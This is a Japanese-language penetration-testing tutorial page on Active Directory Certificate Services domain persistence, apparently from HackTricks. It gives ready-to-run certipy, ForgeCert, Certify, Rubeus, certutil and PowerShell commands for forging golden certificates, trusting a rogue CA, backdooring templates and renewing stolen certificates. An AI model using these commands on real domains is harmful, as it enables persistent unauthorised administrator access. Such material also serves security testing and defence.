# <span class="translation-source-anchor" id="ad-cs-domain-persistence"></span>AD CS ドメイン永続化

{{#include ../../../banners/hacktricks-training.md}}

**[https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)で共有されているドメイン永続化手法の概要です。** 詳細については、こちらをご確認ください。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="forging-certificates-with-stolen-ca-certificates-golden-certificate---dpersist1"></span>盗んだ CA 証明書を使った証明書の偽造（ゴールデン証明書）- DPERSIST1

証明書が CA 証明書かどうかは、どのように判断できますか？

次の条件を満たす場合、その証明書は CA 証明書であると判断できます。<sup>[[5]](#references)</sup>

- 証明書は CA サーバーに保存され、秘密キーはマシンの DPAPI によって保護されています。OS が対応している場合は、TPM/HSM などのハードウェアによって保護されます。
- 証明書の Issuer フィールドと Subject フィールドが、どちらも CA の識別名と一致している。
- 「CA Version」拡張は、CA 証明書にのみ含まれています。
- 証明書に拡張キー使用法（EKU）フィールドがない。

この証明書の秘密キーを抽出するには、CA サーバー上の `certsrv.msc` ツールを使う方法が、組み込み GUI でサポートされている手段です。ただし、この証明書はシステム内に保存されている他の証明書と変わらないため、[THEFT2 手法](certificate-theft.md#user-certificate-theft-via-dpapi-theft2)などの方法で抽出できます。

Certipy を使って、次のコマンドで証明書と秘密キーを取得することもできます。<sup>[[2]](#references)</sup>

```bash
certipy ca 'corp.local/administrator@ca.corp.local' -hashes :123123.. -backup
```

CA 証明書とその秘密キーを `.pfx` 形式で取得したら、[ForgeCert](https://github.com/GhostPack/ForgeCert) などのツールを使って有効な証明書を生成できます。

```bash
# Generating a new certificate with ForgeCert
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword Password123! --Subject "CN=User" --SubjectAltName localadmin@theshire.local --NewCertPath localadmin.pfx --NewCertPassword Password123!

# Generating a new certificate with certipy
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local -subject 'CN=Administrator,CN=Users,DC=CORP,DC=LOCAL'

# Authenticating using the new certificate with Rubeus
Rubeus.exe asktgt /user:localdomain /certificate:C:\ForgeCert\localadmin.pfx /password:Password123!

# Authenticating using the new certificate with certipy
certipy auth -pfx administrator_forged.pfx -dc-ip 172.16.126.128
```

> [!WARNING]
> 証明書の偽造対象となるユーザーは有効であり、処理を成功させるには Active Directory で認証できる必要があります。krbtgt のような特殊なアカウントの証明書を偽造しても効果はありません。

この偽造証明書は、指定された有効期限まで**有効**であり、**ルート CA 証明書が有効である限り**使用できます（通常は 5 年から**10 年以上**です）。**マシン**にも有効なため、**S4U2Self**と組み合わせることで、攻撃者は CA 証明書が有効な間、**任意のドメインマシンで永続的なアクセスを維持できます**。\
さらに、この方法で**生成された証明書**は、CA がそれらを認識していないため、**失効させることができません**。

### <span class="translation-source-anchor" id="operating-under-strong-certificate-mapping-enforcement-2025"></span>強力な証明書マッピングの強制（2025 年以降）への対応

2025 年 2 月 11 日以降（KB5014754 の展開後）、ドメインコントローラーでは証明書マッピングが既定で**完全強制**になります。つまり、偽造証明書には次のいずれかが必要です。

- 対象アカウントへの強力なバインド（SID セキュリティ拡張など）を含める、または
- 対象オブジェクトの `altSecurityIdentities` 属性に明示的な強力なマッピングを設定する。<sup>[[1]](#references)</sup>

永続化のための確実な方法は、盗んだエンタープライズ CA に連なる偽造証明書を発行し、被害者のプリンシパルに明示的な強力なマッピングを追加することです。

```powershell
# Example: map a forged cert to a target account using Issuer+Serial (strong mapping)
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'           # reverse DN format expected by AD
$SerialR = '1200000000AC11000000002B'                  # serial in reversed byte order
$Map     = "X509:<I>$Issuer<SR>$SerialR"             # strong mapping format
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

説明
- SID セキュリティ拡張を含む偽造証明書を作成できる場合は、完全強制下でも暗黙的にマッピングされます。それ以外の場合は、明示的な強力なマッピングを使用してください。明示的なマッピングの詳細については、[アカウントの永続化](account-persistence.md)をご覧ください。
- 失効させても、ここでは防御側の役には立ちません。偽造された証明書は CA データベースに登録されていないため、失効させることができません。

#### <span class="translation-source-anchor" id="full-enforcement-compatible-forging-sid-aware"></span>Full Enforcement に対応した偽造（SID 対応）

ツールが更新され、SID を直接埋め込めるようになりました。これにより、DC が弱いマッピングを拒否する場合でもゴールデン証明書を使用できます。<sup>[[3]](#references)</sup>

```bash
# Certify 2.0 integrates ForgeCert and can embed SID
Certify.exe forge --ca-pfx CORP-DC-CA.pfx --ca-pass Password123! \
  --upn administrator@corp.local --sid S-1-5-21-1111111111-2222222222-3333333333-500 \
  --outfile administrator_sid.pfx

# Certipy also supports SID in forged certs
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local \
  -sid S-1-5-21-1111111111-2222222222-3333333333-500 -out administrator_sid.pfx
```

SID を埋め込めば、監視対象となる可能性のある `altSecurityIdentities` に手を加えることなく、強力なマッピングチェックを満たせます。

## <span class="translation-source-anchor" id="trusting-rogue-ca-certificates---dpersist2"></span>不正な CA 証明書を信頼させる - DPERSIST2

`NTAuthCertificates` オブジェクトは、その `cacertificate` 属性に 1 つ以上の**CA 証明書**を含むよう定義されており、Active Directory（AD）はこれを利用します。**ドメイン コントローラー**による検証プロセスでは、認証に使用する**証明書**の Issuer フィールドで**指定された CA**に一致するエントリがないか、`NTAuthCertificates` オブジェクトを確認します。一致するものが見つかると、認証が続行されます。<sup>[[5]](#references)</sup>

攻撃者がこの AD オブジェクトを制御できる場合、自己署名 CA 証明書を `NTAuthCertificates` オブジェクトに追加できます。通常、このオブジェクトの変更権限が付与されるのは、**フォレスト ルート ドメイン**の **Enterprise Admin** グループのメンバー、および **Domain Admins** または **Administrators** だけです。`certutil.exe` を使用し、コマンド `certutil.exe -dspublish -f C:\Temp\CERT.crt NTAuthCA` を実行して、`NTAuthCertificates` オブジェクトを編集できます。または、[**PKI Health Tool**](https://docs.microsoft.com/en-us/troubleshoot/windows-server/windows-security/import-third-party-ca-to-enterprise-ntauth-store#method-1---import-a-certificate-by-using-the-pki-health-tool) を使用します。

この手法で役立つその他のコマンド：

```bash
# Add/remove and inspect the Enterprise NTAuth store
certutil -enterprise -f -AddStore NTAuth C:\Temp\CERT.crt
certutil -enterprise -viewstore NTAuth
certutil -enterprise -delstore NTAuth <Thumbprint>

# (Optional) publish into AD CA containers to improve chain building across the forest
certutil -dspublish -f C:\Temp\CERT.crt RootCA          # CN=Certification Authorities
certutil -dspublish -f C:\Temp\CERT.crt CA               # CN=AIA
```

この機能は、以前に説明した ForgeCert を使用して証明書を動的に生成する手法と組み合わせると、特に有効です。

> 2025年以降のマッピングに関する考慮事項：不正な CA を NTAuth に配置しても、発行元 CA への信頼が確立されるだけです。DC が **Full Enforcement** の場合、ログオンにリーフ証明書を使用するには、リーフ証明書に SID セキュリティ拡張が含まれているか、対象オブジェクトに強力な明示的マッピング（例：`altSecurityIdentities` の Issuer+Serial）が設定されている必要があります。{{#ref}}account-persistence.md{{#endref}} を参照してください。

## <span class="translation-source-anchor" id="malicious-misconfiguration---dpersist3"></span>悪意ある設定ミス - DPERSIST3

AD CS コンポーネントの**セキュリティ記述子の変更**による**永続化**の機会は豊富にあります。「[ドメインの昇格](domain-escalation.md)」セクションで説明した変更は、権限を昇格させた攻撃者によって悪意を持って実施される可能性があります。これには、次のような機密性の高いコンポーネントへの「制御権限」（WriteOwner/WriteDACL など）の追加が含まれます。<sup>[[5]](#references)</sup>

- **CA サーバーの AD コンピューター**オブジェクト
- **CA サーバーの RPC/DCOM サーバー**
- **`CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`** 内の**すべての子孫 AD オブジェクトまたはコンテナー**（証明書テンプレート コンテナー、証明機関コンテナー、NTAuthCertificates オブジェクトなど）
- 組織によって**明示的に委任された、CAまたはテンプレートの制御権限を持つADグループ**。組み込みのCert Publishersグループには、AD内のユーザーオブジェクトに証明書を発行する権限があります。ただし、グループに所属しているだけでは、CAやテンプレートの制御権限、または登録権限は付与されません。該当するCAとテンプレートのアクセス許可をそれぞれ確認してください。[Cert Publishersに関するMicrosoftの説明](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers)および [証明書テンプレートのアクセス許可](https://learn.microsoft.com/en-us/intune/configmgr/protect/plan-design/planning-for-certificate-template-permissions)を参照してください。

悪意ある設定の例として、ドメイン内で**昇格された権限**を持つ攻撃者が、既定の **`User`** 証明書テンプレートに **`WriteOwner`** アクセス許可を追加し、その権限のプリンシパルになるケースが挙げられます。これを悪用するには、まず攻撃者が **`User`** テンプレートの所有者を自分に変更します。次に、テンプレートの **`mspki-certificate-name-flag`** を**1**に設定して **`ENROLLEE_SUPPLIES_SUBJECT`** を有効にし、ユーザーが要求にSubject Alternative Nameを指定できるようにします。その後、攻撃者は**テンプレート**を使って**登録**し、代替名として**ドメイン管理者**の名前を指定して、取得した証明書をDAとしての認証に利用できます。

攻撃者がドメインへの長期的な永続化のために設定し得る実用的な項目（詳細と検出方法は{{#ref}}domain-escalation.md{{#endref}}を参照）：

- 要求者がSANを指定できるCAポリシーフラグ（例：`EDITF_ATTRIBUTESUBJECTALTNAME2`を有効にする）。これにより、ESC1に類似した経路が引き続き悪用可能になります。
- 認証に使用できる証明書の発行を許可するテンプレートのDACLまたは設定（例：Client Authentication EKUを追加する、`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`を有効にする）。
- `NTAuthCertificates`オブジェクトまたはCAコンテナーを制御し、防御側がクリーンアップを試みても不正な発行元を継続的に再導入する。

> [!TIP]
> KB5014754適用後の強化された環境では、こうした設定ミスと明示的な強力なマッピング（`altSecurityIdentities`）を組み合わせることで、DCが強力なマッピングを強制していても、発行または偽造した証明書を引き続き使用できます。

### <span class="translation-source-anchor" id="certificate-renewal-abuse-esc14-for-persistence"></span>永続化を目的とした証明書更新の悪用（ESC14）

認証に使用できる証明書（またはEnrollment Agent証明書）を侵害すると、発行元テンプレートが公開されたままで、CAが発行元チェーンを信頼している限り、**無期限に更新**できます。更新によって元のIDとの紐付けを維持したまま有効期間が延長されるため、テンプレートを修正するかCAを再公開しない限り、排除は困難です。<sup>[[4]](#references)</sup>

```bash
# Renew a stolen user cert to extend validity
certipy req -ca CORP-DC-CA -template User -pfx stolen_user.pfx -renew -out user_renewed_2026.pfx

# Renew an on-behalf-of cert issued via an Enrollment Agent
certipy req -ca CORP-DC-CA -on-behalf-of 'CORP/victim' -pfx agent.pfx -renew -out victim_renewed.pfx
```

ドメインコントローラーが**完全適用**モードの場合は、`-sid <victim SID>`を追加する（またはSIDセキュリティ拡張機能を含むテンプレートを使う）ことで、`altSecurityIdentities`を変更せずに、更新されたリーフ証明書の強力なマッピングを維持できます。CA管理者権限を持つ攻撃者は、自分用の証明書を発行する前に`policy\RenewalValidityPeriodUnits`を変更して、更新後の有効期間を延長することもできます。<sup>[[2]](#references)[[4]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft KB5014754 – Windowsドメインコントローラーにおける証明書ベース認証の変更（適用タイムラインと強力なマッピング）](https://support.microsoft.com/en-au/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [Certipy – コマンドリファレンスとforge/authの使用方法](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [3] [SpecterOps – Certify 2.0（SIDサポートを統合したforge機能）](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [ESC14による証明書更新の悪用の概要](https://www.adcs-security.com/attacks/esc14)
- [5] [SpecterOps – Certified Pre-Owned：Active Directory証明書サービスの悪用](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
